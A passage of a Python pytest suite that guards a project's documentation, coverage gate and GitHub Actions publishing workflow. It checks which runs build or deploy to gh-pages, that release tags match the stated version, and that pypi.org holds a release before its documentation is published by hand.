        The one that got past it was a directory junction, a windows feature, so the case was
        exercised on the windows cells of the matrix and reported skipped on the ubuntu ones -
        while the page told a reader that every cell runs everything. A platform makes the
        *spelling* of a second path to a directory differ, not the behaviour under test, so
        the way out is a helper that makes one either way rather than a skip.
        """
        source = (ROOT / "tests" / module).read_text(encoding="utf-8")
        skipping = sorted(
            name for name in pytest_attributes(source) if name.rsplit(".", 1)[1] in SKIPPING
        )
        assert not skipping, (
            f"tests/{module} reaches for {skipping}. A test that does not run reports success: "
            f"make the case run on every platform - tests/conftest.py's directory_link is how "
            f"the last one was - or, if it truly cannot, amend the convention on the developer "
            f"page first"
        )

    def test_no_line_is_exempted_from_the_coverage_gate(self) -> None:
        """The gate is 100 % of lines and branches, and an exemption is how that stops meaning
        anything - one comment at a time, each of them reasonable on its own.

        The one there was sat on ``if TYPE_CHECKING:``, which ``pyproject.toml`` already
        excludes for the whole project, so it exempted nothing and read as though a rule
        needed an escape hatch. The other was ``no branch`` over an arm the suite does
        execute - a stream the language server tests replace - so both spellings are
        weighed here: half the gate is branches, and the comment that excuses one of them
        is the same comment.
        """
        exempted = [
            f"{path.relative_to(ROOT).as_posix()}:{number}"
            for directory in ("src", "tests", "tools", "docker")
            for path in sorted((ROOT / directory).rglob("*.py"))
            for number, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1)
            if re.search(r"pragma:\s*no\s+(cover|branch)", line)
        ]
        assert not exempted, (
            f"these lines are excused from the coverage gate one by one: {exempted}. A branch "
            f"nothing reaches is a branch to delete; one that is reached needs the test that "
            f"reaches it. The project-wide exclusions live in pyproject.toml"
        )

    def test_no_page_recommends_running_the_suite_without_its_summary(self) -> None:
        """``addopts`` carries ``-q`` already, and a second one silences the count.

        A run that passes both prints the dots, the failures and nothing else: no "N passed",
        no coverage total, no statement of whether the gate was met. A page recommending that
        spelling hands a reader a run whose result they have to infer from the exit code.
        """
        shown = [
            (document, line.strip().removeprefix("$ ").strip())
            for document, text in PAGES.items()
            for line in text.splitlines()
            if re.match(r"^\s*(?:\$ )?(?:python -m )?pytest\b", line)
        ]
        assert shown, "no page is recognised as showing a pytest command, so this weighs nothing"
        for document, command in shown:
            assert not re.search(r"(?<!-)-q\b|--quiet\b", command), (
                f"{document} shows `{command}`, which silences the summary: the quiet flag is "
                f"already in the addopts of pyproject.toml"
            )

    def test_the_pages_that_count_the_fixed_checks_are_recognised(self) -> None:
        """Positive control: several pages count them, and the guard has to find them."""
        counting = {page for page in PAGES if fixed_severity_counts(PAGES[page])}
        assert counting, (
            "no page is recognised as counting the checks whose severity is fixed, so the "
            "guard over that count passes on every page without weighing anything"
        )

    def test_the_page_that_counts_the_description_kinds_is_recognised(self) -> None:
        counting = {page for page in PAGES if description_kind_counts(PAGES[page])}
        assert counting, (
            "no page is recognised as counting the description kinds, so the guard over that "
            "count passes on every page without weighing anything"
        )

    @pytest.mark.parametrize("document", ["docs/developer_documentation.rst"])
    def test_the_guard_suites_are_counted_as_they_are_listed(self, document: str) -> None:
        """The page introduces its list with a number, which had to be edited when a fifth
        suite joined it; the README once went on saying four."""
        paragraph = next(
            block
            for block in PAGES[document].split("\n\n")
            if re.search(r"\w+ (?:more )?suites guard", block)
        )
        counted = re.search(r"(\w+) (?:more )?suites guard", paragraph)
        assert counted is not None
        named = set(re.findall(r"tests/test_\w+\.py", paragraph))
        assert NUMBER_WORDS[counted.group(1).lower()] == len(named), (
            f"{document} says {counted.group(1)} suites and names {sorted(named)}"
        )

    def test_the_spec_links_to_its_own_sections(self) -> None:
        """Positive control under the two guards that walk the SPEC's internal links."""
        assert spec_links(), (
            "no internal link is found in the SPEC, so the dangling-anchor guard and the "
            "numbered-link guard both pass over an empty list"
        )

    def test_the_published_schemas_carry_closed_sets(self) -> None:
        """Positive control under the guard that every enumerated value says what it means."""
        found = {kind: len(enumerations_in(published(kind))) for kind in published_kinds()}
        assert any(found.values()), (
            f"no enumeration is found in any published schema, so the per-value documentation "
            f"guard passes over an empty list for every kind: {found}"
        )


MASTER_HEAD = "1" * 40
"""master's newest commit, which a run Publish's completion starts is given as its own."""

TAGGED = "2" * 40
"""The commit a release's tag names, which Publish's run for that release ran on."""


def started_by(event_name: str, ref: str, tag: str = "", run_id: str = "41") -> dict[str, Any]:
    """The context a run of the documentation workflow is given by an event of its own: that
    event's ref, and the newest commit on it. A dispatch has its inputs, the tag it names an
    empty string when it names none, as an input's empty default is; no other event has any."""
    context: dict[str, Any] = {
        "github": {
            "event_name": event_name,
            "ref": ref,
            "ref_name": ref.split("/", 2)[2],
            "sha": MASTER_HEAD,
            "run_id": run_id,
            "event": {},
        }
    }
    if event_name == "workflow_dispatch":
        context["inputs"] = {"tag": tag}
    return context


def completed(
    event: str = "release",
    conclusion: str = "success",
    head_branch: str = "v0.12.0",
    run_id: str = "42",
) -> dict[str, Any]:
    """The context a run Publish's completion starts is given, as GitHub documents
    ``workflow_run``: its own ref and commit are the default branch's - master's newest commit,
    whatever Publish ran on - and Publish's run is in the payload, with the event that started
    it, its conclusion, the commit it ran on and, as ``head_branch``, a release's tag. Publish's
    run for v0.11.0, 35957643647, reads ``"event": "release", "head_branch": "v0.11.0"`` and the
    commit ``v0.11.0`` names as ``head_sha``."""
    return {
        "github": {
            "event_name": "workflow_run",
            "ref": "refs/heads/master",
            "ref_name": "master",
            "sha": MASTER_HEAD,
            "run_id": run_id,
            "event": {
                "workflow_run": {
                    "name": "Publish",
                    "event": event,
                    "conclusion": conclusion,
                    "head_branch": head_branch,
                    "head_sha": TAGGED,
                }
            },
        }
    }


class TestPublishedDocumentation:
    """The documentation is a deliverable with an address, published by ci.

    The two properties pinned here are the ones that fail silently. Everything else about
    ``docs.yml`` announces itself: a build that cannot find its input, or an upload of a
    directory that was never written, is a red run.
    """

    def test_the_published_address_is_the_same_everywhere(self) -> None:
        """A customer reaches the documentation through the package metadata on the index.

        Nothing resolves that url at build time, so a wrong one is a 404 with the product's
        name on it, found by whoever was trying to read the manual. The repository names the
        site's root; a release's sdist carries the ``pyproject.toml`` Publish's build pointed at
        the release's own directory (20:M7), which the suite runs from as well.
        """
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        developer_documentation = (ROOT / "docs" / "developer_documentation.rst").read_text(
            encoding="utf-8"
        )
        stated = metadata["project"]["urls"]["Documentation"]
        assert stated in (DOCS_URL, f"{DOCS_URL}v{__version__}/"), stated
        assert DOCS_URL in README
        assert DOCS_URL in developer_documentation

    def test_the_published_build_treats_warnings_as_errors(self) -> None:
        """Dropping ``-W`` costs nothing visible and quietly ends the guarantee.

        The reference pages are generated from the sources, so a renamed option or a removed
        field turns into a warning about a reference that no longer resolves. With warnings as
        errors that is a failed run; without it the page is published with the section simply
        missing, which nobody notices, because the documentation still builds.
        """
        command = next(line for line in DOCS_WORKFLOW.splitlines() if "sphinx-build" in line)
        assert "-W" in command.split(), (
            f"the published documentation is built without -W: {command.strip()}"
        )

    @pytest.mark.parametrize(
        ("context", "built", "deployed"),
        [
            (started_by("push", "refs/heads/master"), True, True),
            (started_by("pull_request", "refs/pull/5/merge"), True, False),
            (started_by("workflow_dispatch", "refs/heads/master"), True, True),
            (started_by("workflow_dispatch", "refs/heads/feature"), True, False),
            (started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0"), True, True),
            (started_by("workflow_dispatch", "refs/heads/feature", tag="v0.12.0"), True, False),
            (completed(), True, True),
            (completed(conclusion="failure"), False, False),
            (completed(conclusion="cancelled"), False, False),
            (completed(event="workflow_dispatch", head_branch="master"), False, False),
            (completed(event="workflow_dispatch"), False, False),
            (completed(event="pull_request"), False, False),
        ],
        ids=[
            "a push to master",
            "a pull request",
            "a dispatch on master",
            "a dispatch on a branch",
            "a dispatch from master naming a release",
            "a dispatch from a branch naming a release",
            "a release Publish published",
            "a release Publish failed or refused",
            "a release whose Publish was cancelled",
            "Publish's dry run",
            "Publish dispatched from a tag",
            "a pull request's own workflow called Publish",
        ],
    )
    def test_only_master_and_a_release_publish_published_are_ever_deployed(
        self, context: dict[str, Any], built: bool, deployed: bool
    ) -> None:
        """Which runs build the documentation and which deploy it, read off both jobs' ``if:``
        as the runner evaluates them, over the context GitHub gives each run.

        A pull request from a fork proposes arbitrary content and runs on this workflow
        definition, so it builds and never deploys: opening one would otherwise be enough to
        publish somebody else's revision as the product's documentation. A release deploys
        once Publish has published it (20:I3), and only then: Publish completes for every run
        it makes - a dispatch's dry run, a release it refused or failed - and so does a
        workflow called Publish in a pull request from a fork, which is why the event that
        started Publish's run is read as well as its conclusion. A run Publish's completion
        starts is given master as its own ref, so a condition resting on the ref alone would
        deploy every one of them. The deploy job's own condition says so too, so that the
        build's being skipped is not all that keeps a refused release off the site.
        """
        deploys = holds(setting(job(DOCS_WORKFLOW, "deploy"), "if", 4), context)
        assert (
            job_runs(DOCS_WORKFLOW, "build", context),
            job_runs(DOCS_WORKFLOW, "deploy", context),
            deploys,
        ) == (built, deployed, deployed), "(builds, deploys, the deploy job's own if holds)"

    def test_a_release_publishes_no_documentation_by_itself(self) -> None:
        """20:I3. Publish and the documentation both ran on ``release: published``, and neither
        waited for the other. Publish refused a tag naming a version ``pyproject.toml`` did not,
        and failed when its tests or its build did; the documentation, waiting for none of it,
        pushed the release's directory to ``gh-pages`` all the same - where
        ``tools/site_versions.py``, reading what is on disk, crowned it stable and pointed the
        root of the site at it."""
        assert "release" not in events(DOCS_WORKFLOW), (
            "a published release starts the documentation itself, before Publish has said "
            "whether the release is published at all"
        )

    def test_a_release_s_documentation_waits_for_publish(self) -> None:
        """What starts a release's documentation is Publish's run completing, watched by the
        name ``publish.yml`` gives itself."""
        triggers = events(DOCS_WORKFLOW)
        assert "workflow_run" in triggers, (
            "nothing starts the documentation when Publish completes, so a release's "
            "documentation either does not wait for Publish or is never published"
        )
        watched = re.search(r"^    workflows: \[([^]\n]*)\]$", triggers["workflow_run"], re.M)
        named = re.search(r"^name: (.+)$", PUBLISH_WORKFLOW, re.M)
        assert watched is not None and named is not None
        assert watched.group(1).split(", ") == [named.group(1)], (
            f"the documentation waits for {watched.group(1)}, and publish.yml is {named.group(1)}"
        )
        assert re.search(r"^    types: \[completed\]$", triggers["workflow_run"], re.M), (
            "the documentation starts before Publish's run has completed"
        )

    @staticmethod
    def handed(context: dict[str, Any]) -> str:
        """The ``ref`` the build job hands ``actions/checkout`` over ``context``; empty is
        checkout's own default, the run's own commit."""
        checkout = re.search(
            r"- uses: actions/checkout@\S+\n((?:        .*\n)*)", job(DOCS_WORKFLOW, "build")
        )
        assert checkout is not None, "the build job checks nothing out"
        ref = setting(checkout.group(1), "ref", 10)
        return "" if ref is None else text_of(evaluated(ref, context))

    def built(self, context: dict[str, Any]) -> str:
        """The commit the build job checks out over ``context``, as checkout resolves the
        ``ref`` it is handed: the run's own commit for an empty one, a commit as itself, and a
        release's tag as the commit it names, which is ``TAGGED`` here."""
        ref = self.handed(context)
        if not ref:
            return str(context["github"]["sha"])
        return TAGGED if ref.startswith("refs/tags/") else ref

    @pytest.mark.parametrize(
        ("context", "ref"),
        [
            (started_by("push", "refs/heads/master"), ""),
            (started_by("pull_request", "refs/pull/5/merge"), ""),
            (started_by("workflow_dispatch", "refs/heads/feature"), ""),
            (
                started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0"),
                "refs/tags/v0.12.0",
            ),
            (completed(), TAGGED),
        ],
        ids=[
            "a push to master",
            "a pull request",
            "a dispatch",
            "a dispatch naming a release",
            "a release Publish published",
        ],
    )
    def test_a_release_is_built_from_the_commit_its_tag_names(
        self, context: dict[str, Any], ref: str
    ) -> None:
        """A run Publish's completion starts is given master's newest commit as its own, and
        ``actions/checkout`` with no ``ref`` checks out the run's own commit: so the release's
        commit is named, from Publish's run. A dispatch naming a release is given the commit of
        the ref it was run on, master's, and checks out the tag it names, as a tag rather than
        anything else of that name. Every other run leaves ``ref`` empty, which is checkout's own
        default - the event's commit, as before."""
        assert self.handed(context) == ref, (
            f"the build checks out {self.handed(context) or 'the run s own commit'}, not {ref}"
        )

    def test_the_build_says_which_commit_it_built(
        self, tmp_path: Path, git: dict[str, str]
    ) -> None:
        """The deploy job names in its commit the commit the build was of, and only the build
        knows which that is - the run's own, a release's or a tag's - so the build hands it
        over: its step reporting what it checked out, run in a repository here, and its job's
        ``outputs:`` read over what that step wrote."""
        build = job(DOCS_WORKFLOW, "build")
        report = step(build, "Say which commit this build is of")
        name = re.search(r"^        id: (\S+)$", report, re.M)
        assert name is not None, "the step reporting the commit has no id to be read by"
        self.git_in(tmp_path, "init", "--quiet")
        (tmp_path / "page").write_bytes(b"a page\n")
        self.git_in(tmp_path, "add", "page")
        signed = ("-c", "user.name=build", "-c", "user.email=build@example.com")
        self.git_in(tmp_path, *signed, "commit", "--quiet", "--message", "a commit")
        head = self.git_in(tmp_path, "rev-parse", "HEAD").strip()
        done = run_step(report, tmp_path, **git, GITHUB_OUTPUT="output")
        assert done.returncode == 0, done.stdout + done.stderr
        written = dict(
            line.split("=", 1)
            for line in (tmp_path / "output").read_text(encoding="utf-8").splitlines()
        )
        outputs = re.search(r"^    outputs:\n((?:      .*\n)+)", build, re.M)
        assert outputs is not None, "the build job hands the deploy job nothing"
        commit = setting(outputs.group(1), "commit", 6)
        assert commit is not None, "the build job hands over no commit"
        context = {
            **started_by("push", "refs/heads/master"),
            "steps": {name.group(1): {"outputs": written}},
        }
        assert evaluated(commit, context) == head

    def chosen(self, cwd: Path, context: dict[str, Any]) -> subprocess.CompletedProcess[str]:
        """The deploy job's step choosing the directory, run over ``context``."""
        chooser = step(
            job(DOCS_WORKFLOW, "deploy"), "Choose the directory this build is published under"
        )
        return run_step(chooser, cwd, **step_environment(chooser, context), GITHUB_OUTPUT="output")

    @pytest.mark.parametrize(
        ("context", "directory"),
        [
            (started_by("push", "refs/heads/master"), "latest"),
            (started_by("workflow_dispatch", "refs/heads/master"), "latest"),
            (completed(), "v0.12.0"),
            (completed(head_branch="v0.10.0rc1"), "v0.10.0rc1"),
            (started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0"), "v0.12.0"),
        ],
        ids=[
            "a push to master",
            "a dispatch on master",
            "a release",
            "a release candidate",
            "a release named by hand",
        ],
    )
    def test_a_release_is_published_under_its_tag(
        self, tmp_path: Path, context: dict[str, Any], directory: str
    ) -> None:
        """A release's tag is the ``head_branch`` of Publish's run, since the run itself is
        given master as its ref: a step choosing by the run's own event or ref would put the
        release over ``latest``. A dispatch naming a release's tag is run on master as well, and
        is published under the tag it names, not as ``latest``."""
        done = self.chosen(tmp_path, context)
        assert done.returncode == 0, done.stdout + done.stderr
        assert (tmp_path / "output").read_text(encoding="utf-8") == f"name={directory}\n"

    @pytest.mark.parametrize(
        "context",
        [
            completed(head_branch="0.12.0"),
            started_by("workflow_dispatch", "refs/heads/master", tag="0.12.0"),
        ],
        ids=["a release Publish published", "a release named by hand"],
    )
    def test_a_release_tag_without_its_prefix_is_still_refused(
        self, tmp_path: Path, context: dict[str, Any]
    ) -> None:
        """The check the release event's runs made, kept for the runs Publish starts and for a
        release named by hand: a tag the version menu would never list is refused rather than
        published at a url nothing links to (``test_a_release_tag_has_to_carry_its_prefix``)."""
        done = self.chosen(tmp_path, context)
        assert done.returncode == 1, done.stdout + done.stderr
        assert done.stdout.startswith("::error::release tag 0.12.0 does not start with a v")
        assert not (tmp_path / "output").exists()

    @pytest.fixture
    def git(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> dict[str, str]:
        """git configured by nothing but each repository's own settings, here and in the steps
        run: a developer's signing key or line-ending rule has no business in what is asserted."""
        assert shutil.which("git") is not None, "the deploy job's steps run git, so git is needed"
        empty = tmp_path / "gitconfig"
        empty.write_bytes(b"")
        isolated = {"GIT_CONFIG_GLOBAL": empty.as_posix(), "GIT_CONFIG_NOSYSTEM": "1"}
        for name, value in isolated.items():
            monkeypatch.setenv(name, value)
        return isolated

    @staticmethod
    def git_in(cwd: Path, *arguments: str) -> str:
        done = subprocess.run(
            ["git", *arguments], cwd=cwd, capture_output=True, text=True, check=False
        )
        assert done.returncode == 0, f"git {' '.join(arguments)}: {done.stderr}"
        return done.stdout

    def site(self, tmp_path: Path) -> Path:
        """``gh-pages`` as a deploy finds it - master's documentation and v0.11.0's, indexed -
        in a bare repository standing for GitHub's."""
        seed = tmp_path / "seed"
        for name in ("latest", "v0.11.0"):
            (seed / name).mkdir(parents=True)
            (seed / name / "index.html").write_bytes(f"{name} as it was\n".encode())
        site_versions.write_index(seed)
        (seed / ".nojekyll").write_bytes(b"")
        origin = tmp_path / "origin.git"
        self.git_in(
            tmp_path, "init", "--quiet", "--bare", "--initial-branch=gh-pages", "origin.git"
        )
        self.git_in(seed, "init", "--quiet", "--initial-branch=gh-pages")
        self.git_in(seed, "add", "--all")
        signed = ("-c", "user.name=site", "-c", "user.email=site@example.com")
        self.git_in(seed, *signed, "commit", "--quiet", "--message", "the site")
        self.git_in(seed, "push", "--quiet", origin.as_uri(), "gh-pages")
        return origin

    def workspace(self, tmp_path: Path, origin: Path, build: str, page: str = "") -> Path:
        """A deploy job's workspace as its first steps leave it: the script writing the index,
        the build - a page saying ``page``, or the workspace's name - and ``gh-pages`` checked
        out as checkout leaves it, one commit deep."""
        workspace = tmp_path / build
        (workspace / "repository" / "tools").mkdir(parents=True)
        shutil.copy(ROOT / "tools" / "site_versions.py", workspace / "repository" / "tools")
        (workspace / "html").mkdir()
        (workspace / "html" / "index.html").write_bytes(f"{page or build}\n".encode())
        self.git_in(
            workspace, "clone", "--quiet", "--depth=1", "--branch=gh-pages", origin.as_uri(), "site"
        )
        return workspace

    def publish(
        self, workspace: Path, context: dict[str, Any], git: dict[str, str]
    ) -> subprocess.CompletedProcess[str]:
        """The deploy job's steps from the one choosing the directory to the last before the
        read back, run in order over ``context`` as the runner runs them, handed the commit the
        build checked out (``test_the_build_says_which_commit_it_built``); the first to fail
        ends the job."""
        context = {**context, "needs": {"build": {"outputs": {"commit": self.built(context)}}}}
        done = self.chosen(workspace, context)
        assert done.returncode == 0, done.stdout + done.stderr
        name = (workspace / "output").read_text(encoding="utf-8").removeprefix("name=").strip()
        context = {**context, "steps": {"slot": {"outputs": {"name": name}}}}
        deploy = steps_of(job(DOCS_WORKFLOW, "deploy"))
        first = next(n for n, one in enumerate(deploy) if "uses: actions/download-artifact" in one)
        last = next(n for n, one in enumerate(deploy) if one.startswith("name: Ask Pages where"))
        for one in deploy[first + 1 : last]:
            if holds(setting(one, "if", 8), context):
                done = run_step(one, workspace, **step_environment(one, context), **git)
                if done.returncode != 0:
                    break
        return done

    def test_a_release_lands_under_its_tag_beside_what_was_there(
        self, tmp_path: Path, git: dict[str, str]
    ) -> None:
        """The deploy job's steps for a release Publish published, over a site holding master's
        documentation and the release before: the release lands under its tag, nothing else is
        touched, the index crowns it, and the commit saying so names the release's commit
        rather than the run's own, which is master's. Its push lands, so the step stops there,
        with no account of a refusal that never happened."""
        origin = self.site(tmp_path)
        done = self.publish(self.workspace(tmp_path, origin, "release"), completed(), git)
        assert done.returncode == 0, done.stdout + done.stderr
        assert not re.search(r"^attempt \d+:", done.stdout, re.M), (
            f"a push that landed is reported as refused: {done.stdout}"
        )
        held = self.git_in(origin, "ls-tree", "--name-only", "gh-pages").split()
        assert "v0.12.0" in held, f"the release is not published under its tag: the site is {held}"
        assert self.git_in(origin, "show", "gh-pages:v0.12.0/index.html") == "release\n"
        assert self.git_in(origin, "show", "gh-pages:latest/index.html") == "latest as it was\n"
        assert json.loads(self.git_in(origin, "show", "gh-pages:versions.json")) == {
            "stable": "v0.12.0",
            "versions": ["latest", "v0.12.0", "v0.11.0"],
        }
        assert self.git_in(origin, "log", "-1", "--format=%s", "gh-pages") == (
            f"docs: publish v0.12.0 from {TAGGED}\n"
        )

    @pytest.mark.parametrize(
        "context",
        [started_by("push", "refs/heads/master"), completed()],
        ids=["master's", "a release's"],
    )
    def test_a_deploy_that_would_change_nothing_pushes_nothing(
        self, tmp_path: Path, git: dict[str, str], context: dict[str, Any]
    ) -> None:
        """A deploy with nothing to change on the site - a push to master touching no page, or
        the re-run a failed read-back calls for - commits and pushes nothing, and the step
        passes saying why: committing with nothing staged would fail the step under ``bash -e``
        before the read-back. The second deploy here checks the site out after the first has
        pushed, as a re-run's fresh runner does, and publishes the same build."""
        origin = self.site(tmp_path)
        first = self.publish(self.workspace(tmp_path, origin, "first"), context, git)
        assert first.returncode == 0, first.stdout + first.stderr
        tip = self.git_in(origin, "rev-parse", "gh-pages")
        again = self.workspace(tmp_path, origin, "again", page="first")
        done = self.publish(again, context, git)
        assert done.returncode == 0, done.stdout + done.stderr
        assert "the site is already in this state, nothing to archive" in done.stdout
        assert not re.search(r"^attempt \d+:", done.stdout, re.M), done.stdout
        assert self.git_in(origin, "rev-parse", "gh-pages") == tip, (
            "a deploy changing nothing pushed"
        )

    def test_a_dispatch_can_name_a_release_s_tag(self) -> None:
        """The route for a release pypi.org holds and no re-run of its Publish can finish: a
        dispatch names the release's tag. The input is optional and empty by default, so that a
        dispatch naming none is the dispatch it always was."""
        dispatch = events(DOCS_WORKFLOW)["workflow_dispatch"]
        tag = re.search(r"^      tag:\n((?:        .*\n)+)", dispatch, re.M)
        assert tag is not None, "a dispatch cannot name a release's tag"
        assert setting(tag.group(1), "type", 8) == "string"
        assert setting(tag.group(1), "required", 8) == "false"
        assert setting(tag.group(1), "default", 8) == '""'
        assert setting(tag.group(1), "description", 8) == (
            "The tag of a release pypi.org holds, to publish its documentation when no re-run of "
            "its Publish can"
        ), "the dispatch no longer says what its tag is for"

    @staticmethod
    def check_of_the_tag() -> str:
        return step(
            job(DOCS_WORKFLOW, "build"), "Check the tag names the version its commit states"
        )

    @pytest.mark.parametrize(
        ("context", "checks"),
        [
            (started_by("push", "refs/heads/master"), False),
            (started_by("pull_request", "refs/pull/5/merge"), False),
            (started_by("workflow_dispatch", "refs/heads/master"), False),
            (started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0"), True),
            (completed(), True),
        ],
        ids=[
            "a push to master",
            "a pull request",
            "a dispatch",
            "a release named by hand",
            "a release Publish published",
        ],
    )
    def test_only_a_release_s_run_checks_its_tag(
        self, context: dict[str, Any], checks: bool
    ) -> None:
        """Master's documentation, a pull request's and an ordinary dispatch's name no tag to
        check; a release's run does, whichever of the two routes started it."""
        assert holds(setting(self.check_of_the_tag(), "if", 8), context) == checks

    @pytest.mark.parametrize(
        ("tag", "version", "refused"),
        [("v0.12.0", "0.12.0", False), ("v0.12.0", "0.12.1", True), ("0.12.0", "0.12.0", True)],
        ids=["the tag of the version", "another version's tag", "the version without its v"],
    )
    @pytest.mark.parametrize("route", ["a release Publish published", "a release named by hand"])
    def test_a_tag_naming_another_version_than_its_commit_is_refused(
        self, tmp_path: Path, route: str, tag: str, version: str, refused: bool
    ) -> None:
        """Publish refuses a release whose tag is not ``v`` and the version ``pyproject.toml``
        states, before it uploads anything - the whole tag, its ``v`` included, as
        ``test_a_release_tag_has_to_carry_its_prefix`` pins there. A tag named by hand has no
        run of Publish to read, so the build makes the same check of the tree it checked out,
        and refuses to publish documentation under a version that commit does not state, a tag
        typed wrong; a release Publish published passes it again."""
        context = (
            completed(head_branch=tag)
            if route == "a release Publish published"
            else started_by("workflow_dispatch", "refs/heads/master", tag=tag)
        )
        (tmp_path / "pyproject.toml").write_bytes(
            f'[project]\nname = "ddd-tool"\nversion = "{version}"\n'.encode()
        )
        check = self.check_of_the_tag()
        done = run_step(check, tmp_path, **step_environment(check, context))
        if not refused:
            assert done.returncode == 0, done.stdout + done.stderr
            return
        assert done.returncode == 1, done.stdout + done.stderr
        assert done.stdout.splitlines() == [
            f"::error::tag {tag} is not v{version}, the version pyproject.toml states at the",
            "::error::commit it names. A release's documentation is published under its tag,",
            "::error::which has to be v and that version; name the tag of a release.",
        ]

    @staticmethod
    def asking_pypi() -> str:
        """The build's step asking pypi.org for the version a release named by hand states."""
        return step(job(DOCS_WORKFLOW, "build"), "Check pypi.org holds the version the tag names")

    @pytest.mark.parametrize(
        ("context", "asks"),
        [
            (started_by("push", "refs/heads/master"), False),
            (started_by("pull_request", "refs/pull/5/merge"), False),
            (started_by("workflow_dispatch", "refs/heads/master"), False),
            (started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0"), True),
            (completed(), False),
        ],
        ids=[
            "a push to master",
            "a pull request",
            "a dispatch",
            "a release named by hand",
            "a release Publish published",
        ],
    )
    def test_only_a_release_named_by_hand_asks_pypi_org(
        self, context: dict[str, Any], asks: bool
    ) -> None:
        """A release Publish published is on pypi.org, as Publish's success, which the build's
        ``if:`` reads, says. A release named by hand has no run of Publish to read, so its run
        asks the index itself; no other run names a release."""
        assert holds(setting(self.asking_pypi(), "if", 8), context) == asks

    def test_pypi_org_is_asked_before_anything_is_built(self) -> None:
        """After the tag is held to the version its commit states, the version asked for, and
        before the diagram tools, the documentation's requirements and sphinx are installed or
        run: a release pypi.org does not hold costs a refusal, and no build."""
        build = job(DOCS_WORKFLOW, "build")
        steps = [
            "- name: Check the tag names the version its commit states",
            "- name: Check pypi.org holds the version the tag names",
            "- name: Install the diagram tools",
            '- run: pip install -e ".[docs]"',
            "- run: sphinx-build",
        ]
        missing = [one for one in steps if one not in build]
        assert not missing, f"the build has no {missing}"
        order = [build.index(one) for one in steps]
        assert order == sorted(order), "pypi.org is asked once the documentation is building"

    @staticmethod
    def pypi_answering(status: str, body: str) -> str:
        """bash standing in for ``curl`` as pypi.org answers it: ``body`` written to the file
        ``-o`` names, ``status`` printed as ``-w '%{http_code}'`` prints one, and the arguments
        it was given kept in ``asked``. With no status no answer comes, as where pypi.org cannot
        be reached: curl prints ``000`` and exits 6."""
        answer = f"printf %s {shlex.quote(status)}" if status else "printf 000\n  return 6"
        return (
            "curl() {\n"
            '  printf "%s\\n" "$*" >> asked\n'
            '  while [ "$#" -gt 0 ]; do\n'
            f'    if [ "$1" = -o ]; then printf %s {shlex.quote(body)} > "$2"; fi\n'
            "    shift\n"
            "  done\n"
            f"  {answer}\n"
            "}\n"
        )

    HELD = json.dumps(
        {
            "info": {"name": "ddd-tool", "version": "0.12.0"},
            "urls": [
                {"filename": "ddd_tool-0.12.0-py3-none-any.whl"},
                {"filename": "ddd_tool-0.12.0.tar.gz"},
            ],
        }
    )
    """What pypi.org's json says of a version it holds, as it says it of 0.11.0: the version,
    and its files under ``urls``."""

    @pytest.mark.parametrize(
        ("status", "body", "outcome"),
        [
            ("200", HELD, "held"),
            ("404", '{"message": "Not Found"}', "not held"),
            ("200", json.dumps({"info": {"version": "0.12.0"}, "urls": []}), "not held"),
            ("503", "", "unknown"),
            ("", "", "unknown"),
        ],
        ids=[
            "a version pypi.org holds",
            "a version pypi.org lacks",
            "a version it lists with no file",
            "pypi.org failing",
            "pypi.org out of reach",
        ],
    )
    def test_a_release_named_by_hand_is_published_only_where_pypi_org_holds_it(
        self, tmp_path: Path, status: str, body: str, outcome: str
    ) -> None:
        """20:I3 by the route by hand. A release's run goes on once Publish has succeeded,
        which says its version reached pypi.org; a dispatch naming a release's tag has no such
        run, so the build asks pypi.org's json for the tag's version, run under bash here with
        the answer faked. Where pypi.org holds a file of it, the build goes on. Where it holds
        none, the build refuses: the documentation of a version pip cannot install would be
        published, and crowned stable were it the newest. Its reader is sent where the steps of
        a release send a release that never reached pypi.org: made again, its tag with it.
        Where pypi.org gives no answer to read, nothing is known, and it refuses as well, to be
        dispatched again."""
        (tmp_path / "runner-temp").mkdir()
        dispatched = started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0")
        asking = self.asking_pypi()
        done = run_step(
            asking,
            tmp_path,
            stand_ins=self.pypi_answering(status, body),
            **step_environment(asking, dispatched),
            RUNNER_TEMP="runner-temp",
        )
        asked = (tmp_path / "asked").read_text(encoding="utf-8").splitlines()
        assert [line.split()[-1] for line in asked] == [
            "https://pypi.org/pypi/ddd-tool/0.12.0/json"
        ], f"pypi.org was asked {asked}"
        said = {
            "held": ["pypi.org holds ddd-tool 0.12.0: 2 file(s)"],
            "not held": [
                "::error::pypi.org holds no file of ddd-tool 0.12.0: the release v0.12.0 has",
                "::error::not reached it, so its documentation would describe a version pip",
                "::error::cannot install. Only a release pypi.org holds is published by hand.",
                "::error::Delete the release and its tag, fix master and create the release",
                "::error::again, as the steps of a release say: its documentation is then",
                "::error::published once its Publish succeeds.",
            ],
            "unknown": [
                f"::error::pypi.org gave {status or 'no answer'} when asked for ddd-tool 0.12.0,"
                " so whether",
                "::error::it holds the release v0.12.0 is not known, and nothing is published.",
                "::error::Run this dispatch again once pypi.org answers.",
            ],
        }[outcome]
        assert done.returncode == (0 if outcome == "held" else 1), done.stdout + done.stderr
        assert done.stdout.splitlines() == said

    def test_the_workflow_says_which_release_is_published_by_hand_and_what_that_checks(
        self,
    ) -> None:
        """20:I3 in the workflow's own words: the route by hand is for a release pypi.org holds,
        and refuses before anything is built a version pypi.org holds no file of; what a
        release's run reads besides, it cannot check; and a release pypi.org never received is
        made again instead. The tag check says what it refuses, and no more."""
        said = comments_of(DOCS_WORKFLOW)
        claims = {
            "which release": "A release pypi.org holds whose Publish no re-run can finish",
            "what it refuses": "and refuses, before anything is built, a version pypi.org holds "
            "no file of.",
            "what it cannot check": "What it cannot check is what a release's run reads "
            "besides, Publish's success, every job of it",
            "a release pypi.org never received": "A release that never reached pypi.org is not "
            "published by hand",
            "the dispatch": "for a release pypi.org holds whose Publish no re-run can finish",
            "why the build asks": "a dispatch naming a tag has no run of Publish to read, so it "
            "asks pypi.org's json for the version the tag names",
            "what would crown it": "which the site's version index would crown stable were it the "
            "newest",
            "what the tag check refuses": "this is what refuses one naming a version its commit "
            "does not state, whose documentation would be published under another version's name",
